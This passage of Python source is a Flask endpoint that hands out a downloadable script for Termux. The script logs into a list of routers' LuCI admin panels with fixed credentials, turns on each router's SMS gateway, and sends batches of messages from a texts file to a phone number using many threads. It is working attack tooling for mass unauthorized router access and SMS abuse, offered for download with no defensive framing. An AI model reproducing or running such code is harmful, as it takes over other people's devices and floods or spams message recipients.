    for proto in ("https","http"):
        try:
            base=f"{{proto}}://{{host}}:{{port}}"
            url=f"{{base}}/cgi-bin/luci"
            r=session.post(url, data={{"luci_username":ROUTER_USER,"luci_password":ROUTER_PASS}},
                headers={{"Content-Type":"application/x-www-form-urlencoded","Origin":base,"Referer":url}},
                timeout=12, allow_redirects=False, verify=False)
            if r.status_code in (301,302):
                loc=r.headers.get("Location","")
                if "stok=" in loc:
                    return proto, loc.split("stok=")[1].split("/")[0].split(";")[0]
            if r.status_code==200 and "stok=" in r.url:
                return proto, r.url.split("stok=")[1].split("/")[0]
        except: continue
    return None, None

def enable_gw(session, proto, host, port, stok):
    base=f"{{proto}}://{{host}}:{{port}}"
    url=f"{{base}}/cgi-bin/luci/;stok={{stok}}/admin/services/sms/smsgateway"
    try: session.get(url+"/", timeout=8, verify=False)
    except: pass
    try:
        files={{"cbi.submit":(None,"1"),"cbi.cbe.sms.gateway.enabled":(None,"1"),
               "cbid.sms.gateway.enabled":(None,"1"),"cbid.sms.gateway.username":(None,SMS_USER),
               "cbid.sms.gateway.password":(None,SMS_PASS),"cbi.apply":(None,"Save & Apply")}}
        r=session.post(url, files=files, timeout=15, verify=False)
        if r.status_code==200: return True
    except: pass
    try:
        data={{"cbi.submit":"1","cbi.cbe.sms.gateway.enabled":"1","cbid.sms.gateway.enabled":"1",
              "cbid.sms.gateway.username":SMS_USER,"cbid.sms.gateway.password":SMS_PASS,"cbi.apply":"Save & Apply"}}
        r=session.post(url, data=data, headers={{"Content-Type":"application/x-www-form-urlencoded"}}, timeout=15, verify=False)
        if r.status_code==200: return True
    except: pass
    return False

def send_sms(session, proto, host, port, text):
    url=f"{{proto}}://{{host}}:{{port}}/cgi-bin/sms_send"
    try:
        r=session.get(url, params={{"username":SMS_USER,"password":SMS_PASS,"number":PHONE,"text":text}}, timeout=12, verify=False)
        return r.status_code==200
    except: return False

def process(target, texts):
    full=normalize(target)
    if not full: return full, False, "INVALID"
    host,port=full.split(":")
    s=requests.Session(); s.verify=False
    proto,stok=login(s,host,port)
    if not stok: return full, False, "LOGIN FAIL"
    if not enable_gw(s,proto,host,port,stok):
        time.sleep(1)
        if not enable_gw(s,proto,host,port,stok):
            return full, False, "GATEWAY FAIL"
    time.sleep(1.2)
    ok_c=0
    for i in range(MSG_PER_IP):
        text=random.choice(texts)
        if send_sms(s,proto,host,port,text): ok_c+=1
        time.sleep(random.uniform(DELAY_MIN, DELAY_MAX))
    if ok_c>0: return full, True, f"SENT {{ok_c}}/{{MSG_PER_IP}}"
    return full, False, "SMS FAIL"

def main():
    if not os.path.exists(TARGETS_FILE):
        print("حط ملف targets.txt فيه العناوين (سطر لكل ip:port)"); return
    if not os.path.exists(TEXTS_FILE):
        print("حط ملف texts.txt فيه الرسائل (سطر لكل رسالة)"); return
    texts = load_lines(TEXTS_FILE)
    if not texts:
        print("ملف texts.txt فارغ"); return
    all_t=load_lines(TARGETS_FILE)
    done=load_checked()
    rem=[t for t in all_t if normalize(t) not in done]
    print(f"إجمالي: {{len(all_t)}} | تم: {{len(done)}} | متبقي: {{len(rem)}} | نصوص: {{len(texts)}}")
    if not rem: print("ما في شيء"); return
    succ=0
    with ThreadPoolExecutor(max_workers=WORKERS) as ex:
        futs=[ex.submit(process,t,texts) for t in rem]
        for fut in as_completed(futs):
            t,ok,msg=fut.result()
            append(CHECKED_FILE, t)
            if ok:
                succ+=1
                append(SUCCESS_FILE, f"{{t}} | {{msg}}")
                print(f"[+] {{t}} | {{msg}}")
            else:
                print(f"[-] {{t}} | {{msg}}")
    print(f"\\nانتهى | ناجح: {{succ}}")

if __name__=="__main__":
    main()
'''
    return Response(
        script, mimetype="text/x-python",
        headers={"Content-Disposition": f"attachment;filename=sms_sender_termux_slot{slot}.py"}
    )

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 10000))
    app.run(host="0.0.0.0", port=port)
